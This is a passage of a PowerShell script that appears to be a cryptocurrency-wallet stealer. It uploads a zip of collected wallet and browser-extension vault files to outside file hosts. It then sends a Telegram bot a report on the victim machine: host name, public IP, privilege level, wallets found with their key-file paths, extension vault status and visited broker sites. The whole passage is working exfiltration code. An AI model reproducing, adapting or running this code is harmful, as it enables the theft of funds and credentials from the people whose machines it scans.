                    if ("$resp5" -match '"url":"(https[^"]+)"') { $upLink = $Matches[1]; $upHost = $h5 }
                } catch {}
                if (-not $upLink) { Prog "    [5/5] $h5 failed" Yellow; $script:upTried += $h5 }
            }
        }

        if ($upLink) {
            Out ("UPLOADED -> {0}   [{1}]" -f $upLink, $upHost) Green
            try { [System.IO.File]::WriteAllText("$fullZipU.link.txt", $upLink); Prog "    link saved beside zip: $fullZipU.link.txt" DarkGray } catch {}
        } else {
            $script:failNotes.Add(("UPLOAD FAILED - stopped after trying: {0}; zip remains on disk" -f ($script:upTried -join ', ')))
            Out "UPLOAD FAILED - every host rejected the file; the zip remains on disk." Red
        }
    }
}

# ---------- Notify: send final status to Telegram (ALWAYS runs; never blocks scan) ----------
function TGSend([string]$txt) {
    $tgc = "$env:SystemRoot\System32\curl.exe"
    if (-not (Test-Path $tgc)) { $tgc = 'curl.exe' }
    # Write each chunk to a UTF-8 file and let curl read it (passing unicode as argv mangles it)
    $tmpMsg = Join-Path ([System.IO.Path]::GetTempPath()) ("wt_tg_" + [guid]::NewGuid().ToString('N').Substring(0,8) + ".txt")
    $sentAny = 0
    while ($txt.Length -gt 0) {
        $chunk = $txt
        if ($chunk.Length -gt 3500) {
            $cut = $chunk.LastIndexOf("`n", 3400)
            if ($cut -lt 1000) { $cut = 3500 }
            $chunk = $chunk.Substring(0, $cut)
        }
        [System.IO.File]::WriteAllText($tmpMsg, $chunk, (New-Object System.Text.UTF8Encoding $false))
        $r = & $tgc -s --max-time 40 -X POST ("https://api.telegram.org/bot$TGToken/sendMessage") --data-urlencode "chat_id=$TGChat" --data-urlencode "text@$tmpMsg" 2>$null
        if ("$r" -match '"ok":true') { $sentAny++ }
        $txt = $txt.Substring($chunk.Length).TrimStart("`n")
        Start-Sleep -Milliseconds 400
    }
    Remove-Item $tmpMsg -Force
    return $sentAny
}

try {
    $script:stage = 'notify'
    $tgc2 = "$env:SystemRoot\System32\curl.exe"
    if (-not (Test-Path $tgc2)) { $tgc2 = 'curl.exe' }

    # ---- Host identity card ----
    $winId = [System.Security.Principal.WindowsIdentity]::GetCurrent()
    $isAdminRole = ([System.Security.Principal.WindowsPrincipal]$winId).IsInRole([System.Security.Principal.WindowsBuiltInRole]::Administrator)
    $privTag = $(if ($env:USERNAME -match 'SYSTEM') { 'NT AUTHORITY\SYSTEM (elevated)' } elseif ($isAdminRole) { "$($winId.Name) (elevated)" } else { "$($winId.Name) (not-elevated)" })
    $pubIP = ''
    try { $pubIP = (& $tgc2 -s --max-time 8 'https://api.ipify.org' 2>$null) } catch {}
    $stamp = (Get-Date -Format 'yyyy-MM-dd HH:mm:ss')
    $tzName = [TimeZoneInfo]::Local.Id

    $tgLines = New-Object System.Collections.Generic.List[string]
    $usersTotal = $script:userResults.Count
    $withF = @($script:userResults | Where-Object { $_.Walls.Count -gt 0 -or $_.Exts.Count -gt 0 -or $_.Broks.Count -gt 0 })

    # Header
    $hh = "🖥🎛 Host: $($env:COMPUTERNAME)"
    if ($pubIP)    { $hh += " | 🌐 Public: $pubIP" }
    $tgLines.Add($hh)
    $tgLines.Add("🔑 Privilege: $privTag")
    $tgLines.Add("🕐 Scanned at: $stamp ($tzName)")
    $tgLines.Add('')
    $tgLines.Add("👤 Users scanned: ${usersTotal} total")
    foreach ($u in $script:userResults) {
        if (($withF | Where-Object { $_.Name -eq $u.Name })) {
            $tgLines.Add("   • $($u.Name) ➜ FOUND 💰✅")
        } else {
            $tgLines.Add("   • $($u.Name) ➜ nothing")
        }
    }

    if ($withF.Count -gt 0) {
        $tgLines.Add('')
        $tgLines.Add('═══════ FINDINGS ═══════')
        foreach ($u in $withF) {
            $tgLines.Add('')
            if ($u.Wallz.Count -gt 0) {
                $tgLines.Add("💰 Wallets ($($u.Wallz.Count)) @$($u.Name):")
                foreach ($wl in $u.Wallz) {
                    $tgLines.Add("   • $($wl.Name) — $($wl.Files) files, $($wl.SizeMB) MB, last write: $($wl.Last)")
                    $tgLines.Add("     🔑 key files: $($wl.Keys)")
                    $tgLines.Add("     📁 $($wl.Path)")
                }
                $tgLines.Add('')
            }
            if ($u.Exts.Count -gt 0) {
                $extGroups = @{}
                foreach ($e in $u.Exts) {
                    if ($e -match '^"([^"]+)".*@ ([^/\s]+)\S*\s.*vault=(YES|NO)') {
                        $en = $Matches[1]; $ebFull = $Matches[2]; $ev = $Matches[3]
                        $eb = $ebFull.Split('/')[0]
                        if (-not $extGroups[$en]) { $extGroups[$en] = @{ Browsers = @(); YesCount = 0; NoCount = 0 } }
                        if ($ev -eq 'YES') { $extGroups[$en].YesCount++ } else { $extGroups[$en].NoCount++ }
                        if ($extGroups[$en].Browsers -notcontains $eb) { $extGroups[$en].Browsers += $eb }
                    }
                }
                $tgLines.Add("🧩 Extensions ($($u.Exts.Count))@$($u.Name):")
                foreach ($gk in $extGroups.Keys) {
                    $g = $extGroups[$gk]
                    $sum = $g.YesCount + $g.NoCount
                    $bTxt = (@($g.Browsers) | ForEach-Object { $_ + ' ✓' }) -join ' | '
                    $vTxt = "vault:YES x$($g.YesCount)"
                    if ($g.NoCount -gt 0) { $vTxt += ", NO x$($g.NoCount)" }
                    $line = "   • $gk x$sum ➜ $bTxt ➜ $vTxt"
                    if ($g.YesCount -eq 0 -and $g.NoCount -gt 0) { $line += " ⚠️(not logged in)" }
                    $tgLines.Add($line)
                }
                $tgLines.Add('')
            }
            if ($u.Broks.Count -gt 0) {
                $tgLines.Add("📊 Brokers visited ($($u.Broks.Count)/$($brokerDomains.Count))@$($u.Name):")
                foreach ($b in $u.Broks) {
                    $bs = @(@($b.Browsers) | ForEach-Object { ($_ -split '/')[0] } | Select-Object -Unique) -join ', '
                    $tgLines.Add("   • $($b.Core) — $($b.Visits) visits @$bs")
                }
                $tgLines.Add('')
            }
        }
    }

    # Collection / links / failures
    $zipPath = ''
    if ($Zip) {
        $zipPath = if ([System.IO.Path]::IsPathRooted($Zip)) { $Zip } else { Join-Path $PWD.ProviderPath $Zip }
        if (Test-Path $zipPath) {
            $zMB = [math]::Round((Get-Item $zipPath).Length / 1MB, 2)
            $lockTag = $(if ($ZipPass) { " 🔒 pass:$ZipPass" } else { '' })
            $nItems = $(if ($script:cntZipItems) { $script:cntZipItems } else { 0 })
            $tgLines.Add("⬆ Collected: ${nItems} items ➜ $zipPath ($zMB MB)$lockTag")
        } elseif (@(($script:userResults | Where-Object { $_.Walls.Count -gt 0 -or $_.Exts.Count -gt 0 })).Count -eq 0) {
            # History-only machine: nothing material exists on disk to collect
            $tgLines.Add("⬆ Nothing to collect — no wallets or extension vaults installed on this machine")
        } else {
            $tgLines.Add("⬆ PACK produced no zip — items kept as folder: ${zipPath}.d")
        }

        # Download link / honest upload-failure report (only when a zip actually exists)
        $haveZipR = $(if ($zipPath) { Test-Path $zipPath } else { $false })
        if ($upLink) { $tgLines.Add("🔗 Download: $upLink 📦 [$upHost]") }
        elseif ($Upload -and $haveZipR) {
            $tgLines.Add("❌ Upload FAILED after trying:")
            $nTry = 1
            foreach ($th in $script:upTried) { $tgLines.Add("   $nTry. $th FAILED"); $nTry++ }
            $tgLines.Add("🛐 Zip still safe locally: $zipPath")
        }
    }

    if ($script:failNotes.Count -gt 0) {
        $tgLines.Add('')
        $tgLines.Add('NOTES:')
        foreach ($fn in ($script:failNotes | Select-Object -First 6)) { $tgLines.Add(' ! ' + $fn) }
    }

    $matFound = @($script:userResults | Where-Object { $_.Walls.Count -gt 0 -or $_.Exts.Count -gt 0 })
    $verdict = ''
    if (-not $withF.Count)      { $verdict = 'CLEAN — NOTHING FOUND ✨' }
    elseif (@($matFound).Count -eq 0)      { $verdict = 'HISTORY-ONLY HIT — broker visits found, NO wallets on disk 📊' }
    elseif ($upLink)            { $verdict = 'FOUND — encrypted & uploaded successfully ✅' }
    elseif ($Upload -and $zipPath -and (-not (Test-Path $zipPath))) { $verdict = 'FOUND but PACK FAILED — items kept as folder 📁' }
    elseif ($Upload)            { $verdict = 'FOUND but UPLOAD FAILED — stopped at upload, zip intact locally ❌' }
    else                        { $verdict = 'FOUND (scan-only, no upload requested)' }
    $tgLines.Add('')
    $tgLines.Add("🎯 Verdict: $verdict")

    $sent = TGSend (($tgLines -join "`n"))
    Prog ("[TG] notification sent ({0} message part(s))" -f $sent) Green
} catch {
    Prog ("[TG] notify failed: " + $_.Exception.Message + " @line " + $_.InvocationInfo.ScriptLineNumber) Yellow
}


if ($Out) {
    # Save a clean UTF-8 (with BOM) report readable on any Windows
    $dir = Split-Path $Out -Parent
    if ($dir -and -not (Test-Path $dir)) { New-Item -ItemType Directory -Path $dir -Force | Out-Null }
    $full = if ([System.IO.Path]::IsPathRooted($Out)) { $Out } else { Join-Path $PWD.ProviderPath $Out }
    [System.IO.File]::WriteAllLines($full, $script:report, (New-Object System.Text.UTF8Encoding $true))
    Prog "[+] Report saved to: $full" Green
}
